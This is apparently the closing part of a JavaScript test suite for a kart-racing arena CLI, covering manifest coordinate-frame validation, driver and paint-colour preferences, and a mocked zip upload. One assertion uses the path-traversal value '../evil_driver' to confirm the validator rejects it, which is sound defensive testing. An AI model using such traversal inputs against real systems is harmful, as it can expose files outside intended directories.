      assert.ok(spamCheck.errors.some((e) => e.code === "TAS_ACTION_EVENTS_EXCEEDED"));
    });

    // 41. Optional manifest.coordinateFrame ("native" | "web-mirrored") validation, prepare & verify forwarding
    await runTest("manifest.coordinateFrame validates native/web-mirrored, rejects invalid values, and flows through prepare + verify", async () => {
      const mOmit = validateManifest(VALID_MANIFEST_BASE);
      assert.strictEqual(mOmit.ok, true);
      assert.strictEqual(mOmit.normalized.coordinateFrame, null);

      const mNative = validateManifest({ ...VALID_MANIFEST_BASE, coordinateFrame: "native" });
      assert.strictEqual(mNative.ok, true);
      assert.strictEqual(mNative.normalized.coordinateFrame, "native");

      const mMirrored = validateManifest({ ...VALID_MANIFEST_BASE, coordinateFrame: "web-mirrored" });
      assert.strictEqual(mMirrored.ok, true);
      assert.strictEqual(mMirrored.normalized.coordinateFrame, "web-mirrored");

      const mBad = validateManifest({ ...VALID_MANIFEST_BASE, coordinateFrame: "left-handed-bogus" });
      assert.strictEqual(mBad.ok, false);
      assert.ok(mBad.errors.some((e) => e.code === "MANIFEST_INVALID_COORDINATE_FRAME"));

      const mBadType = validateManifest({ ...VALID_MANIFEST_BASE, coordinateFrame: 123 });
      assert.strictEqual(mBadType.ok, false);
      assert.ok(mBadType.errors.some((e) => e.code === "MANIFEST_INVALID_COORDINATE_FRAME"));

      // prepareSubmissionDir emits coordinateFrame when specified and rejects invalid values
      const samplerPath = path.join(tmpRoot, "coord_sampler.mjs");
      const modelPath = path.join(tmpRoot, "coord_model.onnx");
      fs.writeFileSync(
        samplerPath,
        "export function precompute() { return { cacheBytes: 0 }; }\nexport function sample() { return new Float32Array(16); }\n",
        "utf8"
      );
      fs.writeFileSync(modelPath, validLinearOnnx);

      const badPrep = await prepareSubmissionDir({
        samplerPath,
        modelPath,
        team: "coord-team",
        outDir: path.join(tmpRoot, "coord_bad_out"),
        coordinateFrame: "invalid-frame",
      });
      assert.strictEqual(badPrep.ok, false);
      assert.ok(badPrep.errors.some((e) => e.code === "MANIFEST_INVALID_COORDINATE_FRAME"));

      const mirroredOut = path.join(tmpRoot, "coord_mirrored_out");
      const okPrep = await prepareSubmissionDir({
        samplerPath,
        modelPath,
        team: "coord-team",
        outDir: mirroredOut,
        coordinateFrame: "web-mirrored",
      });
      assert.strictEqual(okPrep.ok, true, JSON.stringify(okPrep.errors));
      assert.strictEqual(okPrep.manifest.coordinateFrame, "web-mirrored");

      const verMirrored = await verifySubmission(mirroredOut, { steps: 6 });
      assert.strictEqual(verMirrored.ok, true, JSON.stringify(verMirrored.errors));
      assert.strictEqual(verMirrored.metrics.coordinateFrame, "web-mirrored");

      // Legacy submission without manifest.coordinateFrame honors opts.coordinateFrame = "web-mirrored"
      const legacyDir = makeTempSubmission(tmpRoot, "coord_legacy_omitted", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode:
          "export function precompute() { return { cacheBytes: 0 }; }\nexport function sample() { return new Float32Array(16); }\n",
        modelBytes: validLinearOnnx,
      });
      const verLegacyDefault = await verifySubmission(legacyDir, { steps: 6 });
      assert.strictEqual(verLegacyDefault.ok, true, JSON.stringify(verLegacyDefault.errors));
      assert.strictEqual(verLegacyDefault.metrics.coordinateFrame, "native");

      const verLegacyOverride = await verifySubmission(legacyDir, { steps: 6, coordinateFrame: "web-mirrored" });
      assert.strictEqual(verLegacyOverride.ok, true, JSON.stringify(verLegacyOverride.errors));
      assert.strictEqual(verLegacyOverride.metrics.coordinateFrame, "web-mirrored");
    });

    // 42. Optional entrant character & official paint preference (`driverId`/`preferredDriverId`, `officialColorId`/`preferredColorId`)
    await runTest("manifest & submit forward optional driverId and officialColorId preferences and reject invalid values", async () => {
      const mDefault = validateManifest(VALID_MANIFEST_BASE);
      assert.strictEqual(mDefault.ok, true);
      assert.strictEqual(mDefault.normalized.driverId, null);
      assert.strictEqual(mDefault.normalized.officialColorId, null);

      const mExplicit = validateManifest({
        ...VALID_MANIFEST_BASE,
        driverId: "marid",
        officialColorId: 19,
      });
      assert.strictEqual(mExplicit.ok, true, JSON.stringify(mExplicit.errors));
      assert.strictEqual(mExplicit.normalized.driverId, "marid");
      assert.strictEqual(mExplicit.normalized.officialColorId, 19);

      const mAliases = validateManifest({
        ...VALID_MANIFEST_BASE,
        preferredDriverId: "tiera",
        preferredColorId: 54,
      });
      assert.strictEqual(mAliases.ok, true, JSON.stringify(mAliases.errors));
      assert.strictEqual(mAliases.normalized.driverId, "tiera");
      assert.strictEqual(mAliases.normalized.officialColorId, 54);

      const mPlaceholders = validateManifest({
        ...VALID_MANIFEST_BASE,
        driverId: "demo_driver",
        officialColorId: 0,
      });
      assert.strictEqual(mPlaceholders.ok, true);
      assert.strictEqual(mPlaceholders.normalized.driverId, null);
      assert.strictEqual(mPlaceholders.normalized.officialColorId, null);

      const mBadDrv = validateManifest({ ...VALID_MANIFEST_BASE, driverId: "../evil_driver" });
      assert.strictEqual(mBadDrv.ok, false);
      assert.ok(mBadDrv.errors.some((e) => e.code === "MANIFEST_INVALID_DRIVER_ID"));

      const mBadCol = validateManifest({ ...VALID_MANIFEST_BASE, officialColorId: 1000 });
      assert.strictEqual(mBadCol.ok, false);
      assert.ok(mBadCol.errors.some((e) => e.code === "MANIFEST_INVALID_OFFICIAL_COLOR_ID"));

      const mBadColStr = validateManifest({ ...VALID_MANIFEST_BASE, officialColorId: "19" });
      assert.strictEqual(mBadColStr.ok, false);
      assert.ok(mBadColStr.errors.some((e) => e.code === "MANIFEST_INVALID_OFFICIAL_COLOR_ID"));

      // Packed .zip upload forwards driverId & officialColorId extracted from inner manifest.json
      const prefDir = makeTempSubmission(tmpRoot, "pref_appearance_sub", {
        manifest: {
          ...VALID_MANIFEST_BASE,
          team: "pref-team-01",
          kartId: "practicev1",
          driverId: "uni",
          officialColorId: 7,
        },
        samplerCode: "export function sample() { return new Float32Array(16); }\n",
        modelBytes: validLinearOnnx,
      });
      const prefZip = path.join(tmpRoot, "pref_appearance_sub.zip");
      packSubmissionZip(prefDir, prefZip);

      let uploadedBody = null;
      const upRes = await submitSubmission({
        inputPath: prefZip,
        privacy: "standard",
        endpoint: "https://api.arena.rekart.racing",
        board: "single_tt",
        trackId: "village_R01",
        token: "test-token",
        skipVerify: true,
        fetchImpl: async (_url, init) => {
          uploadedBody = JSON.parse(String(init.body || "{}"));
          return new Response(
            JSON.stringify({
              ok: true,
              submissionId: "sub_20261222_pref0001",
              status: "queued_standard_instant",
              privacyMode: "standard",
              queueTier: "standard_instant",
            }),
            { status: 201, headers: { "Content-Type": "application/json" } },
          );
        },
      });
      assert.strictEqual(upRes.ok, true, JSON.stringify(upRes.errors));
      assert.strictEqual(uploadedBody.driverId, "uni");
      assert.strictEqual(uploadedBody.officialColorId, 7);
    });

    console.log(`\nPASS test-arena-cli (${passed}/${passed} suites passed)`);
  } finally {
    fs.rmSync(tmpRoot, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  }
}

main().catch((err) => {
  console.error("FAIL test-arena-cli:", err);
  process.exit(1);
});
